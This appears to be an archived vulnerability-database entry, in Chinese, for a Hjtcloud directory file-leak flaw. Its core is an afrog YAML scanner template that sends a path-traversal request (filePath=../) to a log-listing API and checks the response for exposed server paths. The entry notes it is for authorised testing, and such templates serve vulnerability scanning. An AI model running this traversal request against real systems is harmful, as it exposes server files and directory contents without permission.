---
title: 'hjtcloud-directory-file-leak: Hjtcloud Directory File Leak'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hjtcloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hjtcloud-directory-file-leak.yaml
biupoc_url: https://poc.biu.life/ti/bJmv8IHQ0F3AC-e0HD_ehaWDirJELyE4rxPv6b1LCTlDHX40-7A0T4dE1l96HZDIDyGfHwyRy3MpRD7mJcCHvfKWU6o
references:
- https://cve.imfht.com/poc_detail/f0b391ca38613d78e12f02aecdc45911ac042fef
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://gitextract.com/qi4L/qscan
---

# hjtcloud-directory-file-leak: Hjtcloud Directory File Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bJmv8IHQ0F3AC-e0HD_ehaWDirJELyE4rxPv6b1LCTlDHX40-7A0T4dE1l96HZDIDyGfHwyRy3MpRD7mJcCHvfKWU6o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hjtcloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hjtcloud 存在目录浏览漏洞。

## PoC

```yaml
id: hjtcloud-directory-file-leak

info:
  name: Hjtcloud Directory File Leak
  author: YekkoY
  severity: high
  verified: false
  description: |-
    Hjtcloud 存在目录浏览漏洞。
  reference:
    - https://www.seebug.org/vuldb/ssvid-91762
  tags: hjtcloud,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /him/api/rest/V1.0/system/log/list?filePath=../
    expression: response.status == 200 && response.content_type.contains("application/json") && response.body.bcontains(b"\"absolutePath\":\"/var/logs/")
expression: r0()
```

独立文件：[`pocs/2025/2025_hjtcloud-directory-file-leak-hjtcloud-directory-file-leak.yaml`](../../pocs/2025/2025_hjtcloud-directory-file-leak-hjtcloud-directory-file-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hjtcloud-directory-file-leak.yaml
- https://cve.imfht.com/poc_detail/f0b391ca38613d78e12f02aecdc45911ac042fef
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://gitextract.com/qi4L/qscan
